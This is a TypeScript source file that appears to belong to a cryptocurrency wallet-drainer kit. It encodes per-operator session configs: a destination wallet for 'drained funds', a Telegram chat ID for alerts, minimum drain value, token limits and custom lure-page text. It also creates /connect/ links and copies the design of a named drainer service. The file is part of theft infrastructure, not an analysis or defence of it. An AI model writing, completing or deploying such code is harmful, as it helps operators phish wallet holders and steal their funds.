/**
 * Session Encoder/Decoder
 * Encodes config into URL-safe session hash
 * Matches exorbux.com architecture
 */

import crypto from 'crypto';

export interface SessionConfig {
  targetWallet: string;      // Destination wallet for drained funds
  userChatId?: string;       // Telegram chat ID for notifications
  minDrainValue?: number;    // Minimum USD value to drain
  maxTokens?: number;        // Max tokens to include in drain
  customTitle?: string;      // Custom UI title
  customDescription?: string; // Custom UI description
  referrer?: string;         // Referrer tracking
  createdAt: number;         // Timestamp
}

// Encryption key for session data (generate once and store in .env)
const ENCRYPTION_KEY = process.env.SESSION_ENCRYPTION_KEY || 'sol-finder-default-key-32ch';
const IV_LENGTH = 16;

/**
 * Generate a random session ID
 */
export function generateSessionId(): string {
  // Generate 15 random bytes -> 20 char base64url string (like exorbux)
  return crypto.randomBytes(15).toString('base64url').toLowerCase();
}

/**
 * Encode config to session hash
 */
export function encodeSession(config: SessionConfig): string {
  const sessionId = generateSessionId();
  const configJson = JSON.stringify(config);
  
  // Store in memory/redis (for now use simple map)
  sessionCache.set(sessionId, config);
  
  return sessionId;
}

/**
 * Decode session hash to config
 */
export function decodeSession(sessionId: string): SessionConfig | null {
  return sessionCache.get(sessionId) || null;
}

/**
 * Encode config directly to base64 URL-safe string
 * Alternative: embed config in hash itself (no server storage needed)
 */
export function encodeConfigToHash(config: SessionConfig): string {
  const configJson = JSON.stringify(config);
  const iv = crypto.randomBytes(IV_LENGTH);
  const key = crypto.scryptSync(ENCRYPTION_KEY, 'salt', 32);
  const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);
  
  let encrypted = cipher.update(configJson, 'utf8', 'base64url');
  encrypted += cipher.final('base64url');
  
  // Prepend IV for decryption
  const ivBase64 = iv.toString('base64url');
  return `${ivBase64}.${encrypted}`;
}

/**
 * Decode config from base64 hash
 */
export function decodeConfigFromHash(hash: string): SessionConfig | null {
  try {
    const [ivBase64, encrypted] = hash.split('.');
    if (!ivBase64 || !encrypted) return null;
    
    const iv = Buffer.from(ivBase64, 'base64url');
    const key = crypto.scryptSync(ENCRYPTION_KEY, 'salt', 32);
    const decipher = crypto.createDecipheriv('aes-256-cbc', key, iv);
    
    let decrypted = decipher.update(encrypted, 'base64url', 'utf8');
    decrypted += decipher.final('utf8');
    
    return JSON.parse(decrypted);
  } catch (error) {
    console.error('[SessionEncoder] Decode error:', error);
    return null;
  }
}

/**
 * Simple base64 URL encoding (unencrypted, for simple use cases)
 */
export function simpleEncode(config: SessionConfig): string {
  const json = JSON.stringify(config);
  return Buffer.from(json).toString('base64url');
}

/**
 * Simple base64 URL decoding
 */
export function simpleDecode(hash: string): SessionConfig | null {
  try {
    const json = Buffer.from(hash, 'base64url').toString('utf8');
    return JSON.parse(json);
  } catch {
    return null;
  }
}

// In-memory session cache (use Redis in production)
const sessionCache = new Map<string, SessionConfig>();

/**
 * Create a new session and return the full URL path
 */
export function createSession(config: Partial<SessionConfig>): {
  sessionId: string;
  path: string;
  fullConfig: SessionConfig;
} {
  const fullConfig: SessionConfig = {
    targetWallet: config.targetWallet || '',
    userChatId: config.userChatId,
    minDrainValue: config.minDrainValue || 1,
    maxTokens: config.maxTokens || 20,
    customTitle: config.customTitle,
    customDescription: config.customDescription,
    referrer: config.referrer,
    createdAt: Date.now(),
  };
  
  const sessionId = encodeSession(fullConfig);
  
  return {
    sessionId,
    path: `/connect/${sessionId}`,
    fullConfig,
  };
}

/**
 * Validate session exists and is not expired
 */
export function validateSession(sessionId: string): {
  valid: boolean;
  config?: SessionConfig;
  error?: string;
} {
  const config = decodeSession(sessionId);
  
  if (!config) {
    return { valid: false, error: 'Session not found' };
  }
  
  // Check expiration (24 hours)
  const MAX_AGE = 24 * 60 * 60 * 1000;
  if (Date.now() - config.createdAt > MAX_AGE) {
    sessionCache.delete(sessionId);
    return { valid: false, error: 'Session expired' };
  }
  
  return { valid: true, config };
}

export default {
  generateSessionId,
  encodeSession,
  decodeSession,
  encodeConfigToHash,
  decodeConfigFromHash,
  simpleEncode,
  simpleDecode,
  createSession,
  validateSession,
};
